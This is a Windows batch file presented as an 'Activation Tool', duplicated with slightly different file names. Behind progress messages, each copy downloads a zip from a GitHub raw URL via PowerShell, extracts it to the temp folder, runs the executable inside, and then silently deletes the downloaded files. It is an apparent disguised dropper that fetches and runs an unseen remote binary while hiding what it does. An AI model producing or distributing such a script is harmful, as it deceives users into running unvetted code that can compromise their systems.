
@echo off
color 0A
title Activation Tool
cls

echo.
echo  ============================================
echo        ACTIVATION TOOL - STARTING...
echo  ============================================
echo.

echo  [*] Your activation is in progress.
echo  [*] Please wait while we prepare everything...
echo.

powershell -NoProfile -Command "$ProgressPreference='SilentlyContinue'; Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/zauprojects/Activation/main/Activate0.zip' -OutFile ($env:TEMP+'\Activate0.zip')"

if errorlevel 1 (
    echo.
    echo  [!] Activation preparation failed.
    echo  [!] Please check your internet connection.
    pause
    exit /b 1
)

echo.
echo  [+] Preparation completed!
echo.

echo  [*] Setting up activation...
echo.

powershell -NoProfile -Command "Expand-Archive -LiteralPath ($env:TEMP+'\Activate0.zip') -DestinationPath ($env:TEMP+'\Activate0') -Force"

if errorlevel 1 (
    echo  [!] Setup failed!
    pause
    exit /b 1
)

if not exist "%TEMP%\Activate0\Activate0.exe" (
    echo  [!] Activation program not found!
    pause
    exit /b 1
)

echo.
echo  [*] Your activation is in progress.
echo  [*] Please wait...
echo.

start /wait "" "%TEMP%\Activate0\Activate0.exe"

echo.
echo  ============================================
echo          PROCESS COMPLETED!
echo  ============================================
echo.

del /f /q "%TEMP%\Activate0.zip" >nul 2>&1
rmdir /s /q "%TEMP%\Activate0" >nul 2>&1





@echo off
color 0A
title Activation Tool
cls

echo.
echo  ============================================
echo        ACTIVATION TOOL - STARTING...
echo  ============================================
echo.

echo  [*] Your activation is in progress.
echo  [*] Please wait while we prepare everything...
echo.

powershell -NoProfile -Command "$ProgressPreference='SilentlyContinue'; Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/zauprojects/Activation/main/Activate.zip' -OutFile ($env:TEMP+'\Activate.zip')"

if errorlevel 1 (
    echo.
    echo  [!] Activation preparation failed.
    echo  [!] Please check your internet connection.
    pause
    exit /b 1
)

echo.
echo  [+] Preparation completed!
echo.

echo  [*] Setting up activation...
echo.

powershell -NoProfile -Command "Expand-Archive -LiteralPath ($env:TEMP+'\Activate.zip') -DestinationPath ($env:TEMP+'\Activate') -Force"

if errorlevel 1 (
    echo  [!] Setup failed!
    pause
    exit /b 1
)

if not exist "%TEMP%\Activate\Activate.exe" (
    echo  [!] Activation program not found!
    pause
    exit /b 1
)

echo.
echo  [*] Your activation is in progress.
echo  [*] Please wait...
echo.

start /wait "" "%TEMP%\Activate\Activate.exe"

echo.
echo  ============================================
echo          PROCESS COMPLETED!
echo  ============================================
echo.

del /f /q "%TEMP%\Activate.zip" >nul 2>&1
rmdir /s /q "%TEMP%\Activate" >nul 2>&1

pause
